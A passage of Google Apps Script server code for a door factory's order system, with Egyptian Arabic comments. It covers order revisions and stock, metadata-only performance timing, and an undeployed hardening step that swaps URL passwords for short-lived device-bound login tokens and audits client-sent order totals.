 if(old.superseded||env.hasNewer(String(o.replacesId)))throw permErr294_('REVISE_ALREADY_REVISED');
 if(old.status==='Cancelled')throw permErr294_('REVISE_BASE_CANCELLED');
 if(!(Number(old.displayNo)>0))throw permErr294_('REVISE_BASE_NO_DISPLAY_NO');
 if(o.baseEditCount!==undefined&&o.baseEditCount!==null&&Number(o.baseEditCount)!==Number(old.editCount))throw permErr294_('REVISE_BASE_CHANGED');
 var displayNo=Number(old.displayNo),editCount=(Number(old.editCount)||0)+1;
 var plain={};Object.keys(o).forEach(function(k){plain[k]=o[k];});delete plain.replacesId;delete plain.displayNo;delete plain.editCount;
 var out=createRows294_(plain,{nextDisplay:displayNo});
 out.summary[20]=String(o.replacesId);out.summary[21]=displayNo;out.summary[22]=editCount;out.summary[23]=String(o.editedAt||env.nowText.slice(0,10));out.summary[24]=old.due||out.due;
 out.due=out.summary[24];out.displayNo=displayNo;out.editCount=editCount;
 var carry={},carryP={},oldDelivered=String(old.status)==='Delivered';(old.items||[]).forEach(function(x){carry[x.key]=(carry[x.key]||0)+(oldDelivered?x.qty:x.received);carryP[x.key]=(carryP[x.key]||0)+x.produced;});
 out.items.forEach(function(r){var k=[r[5],r[6],r[17],r[19],r[20],r[21],r[22],r[23]].map(function(z){return String(z==null?'':z).trim();}).join('|'),q=Number(r[10])||0,take=Math.min(q,carry[k]||0);if(take>0){r[COL_ITEM_RECEIVED-1]=take;carry[k]-=take;}var tp=Math.min(q,carryP[k]||0);if(tp>0){r[COL_ITEM_PRODUCED-1]=tp;carryP[k]-=tp;}});
 var delta={},used={},requests=[];
 requests.push(appendRows294_(env.ordersSheetId,[out.summary]));requests.push(appendRows294_(env.itemsSheetId,out.items));
  var oldQ={},oldR={},newQ={},excess=[];
 old.doors.forEach(function(d){var k=doorCode_(d.code)+'|'+String(d.w).trim();if(!String(d.w).trim())return;oldQ[k]=(oldQ[k]||0)+d.qty;oldR[k]=(oldR[k]||0)+(oldDelivered?d.qty:Math.min(d.qty,d.received));});
 (o.items||[]).forEach(function(it){if(it.kind!=='door')return;var code=doorCode_(it.code),w=String(it.w||'').trim(),q=Number(it.qty)||0;if(code&&w&&q)newQ[code+'|'+w]=(newQ[code+'|'+w]||0)+q;});
 Object.keys(oldQ).concat(Object.keys(newQ)).forEach(function(k){if(delta.hasOwnProperty(k))return;var oq=oldQ[k]||0,nq=newQ[k]||0,rc=oldR[k]||0;
  var give=nq<rc?0:Math.max(0,oq-nq),take=Math.max(0,nq-oq);delta[k]=give-take;if(rc>nq)excess.push(k+':+'+(rc-nq));});
 if(STOCK_MANUAL_ONLY_294)delta={};env.stock.forEach(function(r,i){var key=doorCode_(r[0])+'|'+String(r[1]).trim();if(!delta[key]||used[key])return;used[key]=true;
  requests.push({updateCells:{range:{sheetId:env.stockSheetId,startRowIndex:env.stockRowIndices[i],endRowIndex:env.stockRowIndices[i]+1,startColumnIndex:2,endColumnIndex:4},rows:[{values:[createCell294_((Number(r[2])||0)+delta[key]),createCell294_(env.nowText)]}],fields:'userEnteredValue'}});});
 var mark='\u2705 \u0627\u0644\u0637\u0644\u0628 \u0627\u062a\u0639\u062f\u0651\u0644: \u0628\u062f\u0651\u0644\u0647 \u0627\u0644\u0637\u0644\u0628 #'+o.id+' ('+displayNo+'/'+editCount+')'+(excess.length?' | \u0645\u0633\u0644\u0651\u0645 \u0632\u0627\u0626\u062f \u0641\u064a\u0632\u064a\u0627\u064b: '+excess.join(','):'');
 requests.push({updateCells:{range:{sheetId:env.ordersSheetId,startRowIndex:old.rowIndex,endRowIndex:old.rowIndex+1,startColumnIndex:COL_SUPERSEDED-1,endColumnIndex:COL_SUPERSEDED},rows:[{values:[createCell294_(mark)]}],fields:'userEnteredValue'}});
 if(env.notificationRequest)requests.push(env.notificationRequest(o,out,qtyForNotification294_(o)));
 var receipt={id:o.id,token:token,digest:digest,state:'COMPLETE',displayNo:displayNo,editCount:editCount,due:out.due};requests.push(env.receiptRequest(receipt));
 return commitWithJournal294_(env,o,token,digest,requests,out);
}


// v326 stock model (user decision 2026-11-25 12:24 voice note): Stock is edited by the user only (setStock/sheet). Create, edit/revise, cancel, delete and delivery never change it. Reservations are shown by the reports.
var STOCK_MANUAL_ONLY_294 = true;

/* ===== v71 PERF: timings only (no ids, payloads, tokens, names or file ids). Every helper swallows its own errors. ===== */
var PERF_ON_=true;
var PERF_=null;
var PERF_ACTIONS_={archiveOrder:1,cancelOrder:1,purgeArchive:1,restoreDeleted:1,createOrder294:1,createReceipt294:1,deleteDelivered:1,deleteOrder:1,deleteOrderItem:1,factoryArtStage294:1,factoryArtStatus294:1,factoryCutQuote294:1,factoryEditCommit294:1,factoryEditReceipt294:1,factoryEditSnapshot294:1,list:1,listWithItems:1,newOrder:1,orderItems:1,ping:1,prices:1,printRead:1,printStatus:1,setDueBatch:1,setItemAvail:1,setItemProduced:1,setItemQty:1,setItemReceived:1,setOrderMeta:1,setPrices:1,setStatus:1,setStock:1,stock:1,uploadPrint:1};
function perfStart_(kind,action){try{if(!PERF_ON_)return;if(PERF_){PERF_.d=(PERF_.d||0)+1;return;}var a=String(action||'');PERF_={k:kind,a:PERF_ACTIONS_.hasOwnProperty(a)?a:'other',t0:Date.now(),lw:0,lc:0,st:{}};}catch(_){PERF_=null;}}
function perfAdd_(name,ms){try{if(!PERF_)return;var o=PERF_.st[name]||(PERF_.st[name]={n:0,ms:0});o.n++;o.ms+=ms;}catch(_){}}
function perfLW_(ms){try{if(PERF_){PERF_.lw+=ms;PERF_.lc++;}}catch(_){}}
function perfEnd_(ok){
  try{if(PERF_&&PERF_.d>0){PERF_.d--;return;}var p=PERF_;PERF_=null;if(!p)return;p.ok=ok?1:0;p.tot=Date.now()-p.t0;
    var parts=['PERF',p.k,'a='+p.a,'ok='+(ok?1:0),'total='+(Date.now()-p.t0)+'ms','lockWait='+p.lw+'ms','locks='+p.lc];
    Object.keys(p.st).forEach(function(k){parts.push(k+'='+p.st[k].ms+'ms/x'+p.st[k].n);});
    console.log(parts.join(' '));perfStore298_(p);}catch(_){}
}
// v72b: optional metadata-only timing ring, OFF by default. Only while script property PERF_STORE_298 holds a future time (set by perfOn298 from the editor, expires by itself after 3 hours) and only for printStatus, printRead, uploadPrint and createOrder294. Stores action name, ok flag, total ms, lock-wait ms and per-stage ms/count. No ids, urls, tokens, order or customer data. Ping and every other action never touch the property.
function perfStore298_(p){try{if(p.k==='TRIGGER'||!(p.a==='printStatus'||p.a==='printRead'||p.a==='uploadPrint'||p.a==='createOrder294'))return;var pr=PropertiesService.getScriptProperties();if(!(Date.now()<Number(pr.getProperty('PERF_STORE_298')||0)))return;var arr=[];try{arr=JSON.parse(pr.getProperty('PERF_RING_298')||'[]');}catch(_){arr=[];}if(!Array.isArray(arr))arr=[];var st={};Object.keys(p.st).slice(0,12).forEach(function(k){st[k]=[p.st[k].ms,p.st[k].n];});arr.push({t:new Date().toISOString(),a:p.a,ok:p.ok,tot:p.tot,lw:p.lw,st:st});arr=arr.slice(-14);var out=JSON.stringify(arr);if(out.length<8500)pr.setProperty('PERF_RING_298',out);}catch(_){}}
function perfOn298(){var pr=PropertiesService.getScriptProperties();pr.setProperty('PERF_RING_298','[]');pr.setProperty('PERF_STORE_298',String(Date.now()+3*3600000));}
function perfOff298(){PropertiesService.getScriptProperties().setProperty('PERF_STORE_298','0');}
function perfDump298(){Logger.log(PropertiesService.getScriptProperties().getProperty('PERF_RING_298')||'[]');}
function perfWait_(lock,ms){var t=Date.now();try{return lock.waitLock(ms);}finally{perfLW_(Date.now()-t);}}
function perfCall_(name,f,args,self){var t=Date.now();try{return f.apply(self,args);}finally{perfAdd_(name,Date.now()-t);}}
function perfBody_(e){try{var c=e&&e.postData&&e.postData.contents;var m=/^\s*\{\s*"action"\s*:\s*"([A-Za-z0-9_]{1,40})"/.exec(String(c||'').slice(0,200));return m?m[1]:'';}catch(_){return '';}}
function doGet(e){
  var v408Early = v408Get_(e); if (v408Early) return v408Early;   // v408
  perfStart_('GET',(function(){try{return e&&e.parameter&&e.parameter.action||'ping';}catch(_){return '';}})());
  var ok=false;try{var r=doGet_orig_(e);ok=true;return r;}finally{perfEnd_(ok);}
}
function doPost(e){
  var v408Early = v408Post_(e); if (v408Early) return v408Early;   // v408
  perfStart_('POST',perfBody_(e));
  var ok=false;try{var r=doPost_orig_(e);ok=true;return r;}finally{perfEnd_(ok);}
}
function perfTrigger_(name,f){perfStart_('TRIGGER',name);var ok=false;try{var r=f();ok=true;return r;}finally{perfEnd_(ok);}}
function schemaRead294_(){return perfCall_('schemaRead294_',schemaRead294__orig_,arguments,this);}
function assertLegacyCreate294_(){return perfCall_('assertLegacyCreate294_',assertLegacyCreate294__orig_,arguments,this);}
function createReceipt294_(){return perfCall_('createReceipt294_',createReceipt294__orig_,arguments,this);}
function validateOrderArtwork_(){return perfCall_('validateOrderArtwork_',validateOrderArtwork__orig_,arguments,this);}
function uploadPrintPrivate_(){return perfCall_('uploadPrintPrivate_',uploadPrintPrivate__orig_,arguments,this);}
function handlePrivateArt_(){return perfCall_('handlePrivateArt_',handlePrivateArt__orig_,arguments,this);}
function maxOrderDisplayNo_(){return perfCall_('maxOrderDisplayNo_',maxOrderDisplayNo__orig_,arguments,this);}
function itemRowsFor_(){return perfCall_('itemRowsFor_',itemRowsFor__orig_,arguments,this);}
function rateOk_(){return perfCall_('rateOk_',rateOk__orig_,arguments,this);}
function factoryHash294_(){return perfCall_('factoryHash294_',factoryHash294__orig_,arguments,this);}
function artLinked_(){return perfCall_('artLinked_',artLinked__orig_,arguments,this);}
function dispatchCreateNotifications294_(){return perfTrigger_('other',dispatchCreateNotifications294__orig_);}
function cleanupOrderArtwork(){return perfTrigger_('other',cleanupOrderArtwork_orig_);}
function artFind_(){return perfCall_('artFind_',artFind__orig_,arguments,this);}
function artPrivateFolder_(){return perfCall_('artPrivateFolder_',artPrivateFolder__orig_,arguments,this);}

/* ============================================================================
   v408 — Doors server hardening  (prepared locally — NOT deployed)
   ----------------------------------------------------------------------------
   1) كلمة سر المصنع ما بقتش تروح في الرابط:
      بدل &pw=… بيبقى فيه &st=<توكن قصير> بيتولد من POST، مربوط بالجهاز،
      بيتشال من غير ما حد يلمسه (logout)، وصلاحيته ٨ ساعات.
   (٢) الربط بالجهاز اتشال بقرار المستخدم: قايمة الطلبات بترجع برقم التليفون
      زي ما هي بالظبط — من أي جهاز يكتب الرقم. مفيش needBind ولا فترة سماح.
   3) إجمالي الطلب اللي جاي من التطبيق بقى بيتقابل مع مجموع البنود على السيرفر.
      مش بنرفض ومش بنعدّل الأرقام — بنكتب ملاحظة على الطلب + سطر في تبويب Errors.
   ========================================================================== */

var V408_TTL_MS_ = 8 * 3600 * 1000;

// حد محاولات دخول المصنع بالتوكن (rateOk_ بيرجع true لأي نوع مش معرّف، فلازم نسجّله)
try { RATE_LIMITS_.v408login = { limit: 20, window: 600 }; } catch (eR408) {}

function v408Props_() { return PropertiesService.getScriptProperties(); }

function v408Hash_(s) {
  var raw = Utilities.computeDigest(Utilities.DigestAlgorithm.SHA_256, String(s), Utilities.Charset.UTF_8);
  var out = '';
  for (var i = 0; i < raw.length; i++) { var b = (raw[i] + 256) % 256; out += (b < 16 ? '0' : '') + b.toString(16); }
  return out;
}

function v408Rand_() { return (Utilities.getUuid() + Utilities.getUuid()).replace(/-/g, '').toLowerCase(); }

function v408Dev_(v) { return String(v || '').replace(/[^A-Za-z0-9_-]/g, '').slice(0, 40) || 'nodev'; }

function v408Phone9_(v) { return digitsOnly_(v).slice(-9); }

/* ---------- ١) توكن المصنع ---------- */

function v408TokenOk_(tk, dev) {
  tk = String(tk || '');
  if (!/^[a-f0-9]{32,128}$/.test(tk)) return false;
  var rec = '';
  try { rec = v408Props_().getProperty('V408_T_' + v408Hash_(tk)) || ''; } catch (e) { return false; }
  if (!rec) return false;
  var p = rec.split('|');
  if (Number(p[0] || 0) < Date.now()) { v408TokenDrop_(tk); return false; }
  return v408Dev_(p[1]) === v408Dev_(dev);          // التوكن مربوط بالجهاز اللي طلبه
}

function v408TokenDrop_(tk) {
  try { if (tk) v408Props_().deleteProperty('V408_T_' + v408Hash_(tk)); } catch (e) {}
}

/* POST: {action:'v408adminLogin', pw, dev, op}
   كلمة السر تيجي في الجسم مش في الرابط. الرد فيه op بس — التوكن نفسه
   بيتجاب بعدها بـ JSONP عشان no-cors ما بيرجّعش جسم. */
function v408Post_(e) {
  var body = null;
  try { body = JSON.parse(String((e && e.postData && e.postData.contents) || '')); } catch (err) { return null; }
  if (!body || body.action !== 'v408adminLogin') return null;

  var dev = v408Dev_(body.dev);
  if (!rateOk_('v408login', dev)) return json({ ok: false, error: RATE_MSG_ });
  if (!checkAdminPw_(body.pw, dev)) return json({ ok: false, error: adminPwError_() });

  var op = String(body.op || '').toLowerCase();
  if (!/^[a-f0-9]{16,64}$/.test(op)) return json({ ok: false, error: 'op غير صالح' });

  v408Prune_();
  var tk = v408Rand_();
  var exp = Date.now() + V408_TTL_MS_;
  try {
    v408Props_().setProperty('V408_T_' + v408Hash_(tk), String(exp) + '|' + dev);
    v408Props_().setProperty('V408_OP_' + op, tk + '|' + dev + '|' + String(exp));
  } catch (err) { return json({ ok: false, error: 'تعذّر تجهيز الدخول: ' + String(err.message || err) }); }
  return json({ ok: true, op: op });
}

/* تنظيف التوكنات المنتهية — بتتنادى وقت الدخول بس، وبحد ٤٠ مفتاح في المرة */
function v408Prune_() {
  try {
    var pr = v408Props_(), keys = pr.getKeys(), now = Date.now(), n = 0;
    for (var i = 0; i < keys.length && n < 40; i++) {
      var k = keys[i];
      if (k.indexOf('V408_T_') !== 0) continue;
      var v = pr.getProperty(k) || '';
      if (Number(v.split('|')[0] || 0) < now) { pr.deleteProperty(k); n++; }
    }
  } catch (e) {}
}

/* ---------- بوابة doGet ---------- */

function v408Get_(e) {
  var p = (e && e.parameter) || {};
  var cb = p.callback || p.cb || '';
  var action = String(p.action || '');

  // استلام التوكن بعد الدخول (JSONP — بيعدّي CORS)
  if (action === 'v408adminToken') {
    var op = String(p.op || '').toLowerCase();
    var rec = '';
    if (/^[a-f0-9]{16,64}$/.test(op)) {
      try { rec = v408Props_().getProperty('V408_OP_' + op) || ''; } catch (e0) { rec = ''; }
      try { v408Props_().deleteProperty('V408_OP_' + op); } catch (e1) {}   // استخدام واحد
    }
    if (!rec) return reply({ ok: false, error: 'انتهت صلاحية الدخول — جرّب تاني' }, cb);
    var parts = rec.split('|');
    var exp = Number(parts[2] || 0);
    if (!exp || exp < Date.now() || v408Dev_(parts[1]) !== v408Dev_(p.dev)) {
      return reply({ ok: false, error: 'انتهت صلاحية الدخول — جرّب تاني' }, cb);
    }
    return reply({ ok: true, tk: parts[0], exp: exp }, cb);
  }

  if (action === 'v408logout') { v408TokenDrop_(p.st); return reply({ ok: true }, cb); }

  // توكن سليم؟ بنحوّله لكلمة السر جوه السيرفر، فالرابط ما فيهوش كلمة سر.
  if (p.st && v408TokenOk_(p.st, p.dev)) { p.pw = adminPw_(); }

  return null;   // كمّل على المسار القديم زي ما هو
}

/* ---------- ٣) تحقق إجمالي الطلب ---------- */

function v408LineSum_(items) {
  var s = 0;
  for (var i = 0; i < (items || []).length; i++) {
    var it = items[i] || {};
    var unit = Number(it.kind === 'door' ? it.unitPrice : it.price) || 0;
    var q = Number(it.qty) || 0;
    s += Math.round(unit * q * 100) / 100;      // نفس تقريب التطبيق: القرش لكل سطر
  }
  return Math.round(s * 100) / 100;
}

/* مش بنرفض ومش بنصلّح المبلغ — بنعلّم الطلب بس. */
function v408AuditTotal_(o, items) {
  try {
    if (!o) return;
    var claimed = Number(o.total) || 0;
    var real = v408LineSum_(items || o.items || []);
    var diff = Math.round((claimed - real) * 100) / 100;
    if (Math.abs(diff) <= 0.01) return;
    var note = '⚠️ v408: الإجمالي المرسل ' + claimed.toFixed(2) + ' ≠ مجموع البنود ' + real.toFixed(2) + ' (فرق ' + diff.toFixed(2) + ')';
    o.msg = String(o.msg || '') ? (String(o.msg) + ' | ' + note) : note;
    logError_('v408 total mismatch id=' + String(o.id || '') + ' claimed=' + claimed + ' lines=' + real + ' diff=' + diff);
  } catch (e) {}
}
